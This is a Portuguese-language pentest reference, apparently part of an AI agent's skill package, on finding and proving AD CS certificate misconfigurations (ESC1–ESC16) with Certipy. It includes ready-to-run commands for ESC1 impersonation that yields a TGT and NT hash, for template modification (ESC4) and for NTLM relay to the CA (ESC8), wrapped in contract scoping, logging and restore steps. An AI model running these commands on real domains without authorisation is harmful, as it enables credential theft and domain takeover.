# ADCS: classes, pedido e autenticação por certificado

Serve ao passo 10 do `SKILL.md`. No pacote do Kali o binário é `certipy-ad`; por `pipx`, `certipy`.

## Leitura

```bash
certipy find -u <user>@corp.local -p '<senha>' -dc-ip <dc> -vulnerable -stdout
certipy find -u <user>@corp.local -p '<senha>' -dc-ip <dc> -enabled -json -output adcs      # guardar no log
```

A classificação é relativa à conta usada: refaça com cada credencial nova. Leitura não altera nada.

## Classes

A série 5 do Certipy classifica de ESC1 a ESC16. Use o nome que a ferramenta devolve e confira a condição no template ou na CA antes de agir.

| ESC | Condição resumida | Efeito da prova |
|---|---|---|
| ESC1 | Template de autenticação de cliente em que o requerente informa o SAN | Emite um certificado |
| ESC2 | Template com EKU "Any Purpose" ou sem EKU | Emite um certificado |
| ESC3 | Template com EKU de agente de requisição | Emite dois certificados |
| ESC4 | Você pode escrever no template | **Altera o template** |
| ESC5 | Você pode escrever em objeto de PKI no AD | Altera objeto |
| ESC6 | CA com `EDITF_ATTRIBUTESUBJECTALTNAME2` | Emite um certificado |
| ESC7 | Você tem `ManageCA` ou `ManageCertificates` | **Altera a CA** ou aprova pedido |
| ESC8 | Inscrição web por HTTP sem proteção contra relay | Coerção e relay |
| ESC9, ESC10 | Template ou DC sem mapeamento forte, somado a escrita sobre uma conta | Altera atributo de conta |
| ESC11 | Interface RPC da CA sem cifragem obrigatória | Coerção e relay |
| ESC13 | Template ligado a grupo por política de emissão | Emite um certificado |
| ESC14 | Mapeamento explícito fraco em `altSecurityIdentities` | Pode alterar atributo de conta |
| ESC15 | Template de esquema v1 aceita política de aplicação no pedido (CVE-2024-49019) | Emite um certificado |
| ESC16 | CA com a extensão de segurança desabilitada | Emite um certificado; costuma exigir escrita em conta |

ESC12 depende de acesso ao servidor da CA e não se prova por rede. Para as classes 9 a 16, leia a página da classe na wiki do Certipy antes de montar o comando: as condições têm variações que esta tabela não cobre.

## Prova de ESC1

```bash
certipy req -u <user>@corp.local -p '<senha>' -dc-ip <dc> -target <host_da_ca> -ca '<NOME-DA-CA>' \
  -template '<Template>' -upn '<conta_autorizada>@corp.local' -sid '<SID_da_conta_autorizada>'
certipy auth -pfx <conta_autorizada>.pfx -dc-ip <dc>
```

- `-sid` acompanha o `-upn` em domínios com mapeamento forte de certificado em modo de aplicação (KB5014754); sem ele a autenticação é recusada e o teste parece negativo. Não executado contra alvo nesta revisão.
- `-upn` é a conta que o contrato autoriza personificar. Provar com uma conta comum demonstra a falha tanto quanto provar com o administrador do domínio.
- `certipy auth` devolve um TGT e o hash NT da conta: é credencial obtida, com o tratamento de "Dados e credenciais".

Um certificado emitido não se apaga: continua válido até expirar ou ser revogado. Registre no `log.md` o número de série, o template e a CA, apague o `.pfx` ao fim e entregue a revogação como pendência ao cliente.

## Classes que alteram (ESC4, ESC7)

Exigem item nominal. Guarde a configuração antes e restaure logo após a prova.

```bash
# não verificado nesta revisão: os nomes das opções mudaram entre a série 4 e a 5; confira `certipy template -h`
certipy template -u <user>@corp.local -p '<senha>' -dc-ip <dc> -template '<Template>' -save-configuration <Template>.json
# ... alteração e prova ...
certipy template -u <user>@corp.local -p '<senha>' -dc-ip <dc> -template '<Template>' -write-configuration <Template>.json
```

Enquanto o template está alterado, qualquer usuário com direito de inscrição pode usá-lo: mantenha a janela em minutos e registre início e fim. Em ESC7, cada mudança na CA (oficial acrescentado, template habilitado, flag ligada) é uma linha na tabela de alterações com o comando que desfaz.

## ESC8 e ESC11

A prova força uma máquina a autenticar e retransmite a autenticação à CA: vale o gate de coerção e relay do `SKILL.md`, com a máquina coagida nomeada no contrato.

```bash
certipy relay -target 'http://<host_da_ca>' -template '<Template>'       # ESC8; escuta na máquina de ataque
```

O certificado obtido é o da conta de máquina coagida. Se for de um DC, ele autentica como o DC e dá direito de replicação: a partir daí vale o gate de DCSync. Encerre o listener ao fim e registre-o na tabela de alterações (é porta aberta na máquina de ataque).

Sem o gate, a evidência de ESC8 é a leitura: inscrição web ativa por HTTP, ou por HTTPS sem proteção estendida, conforme o `certipy find`.
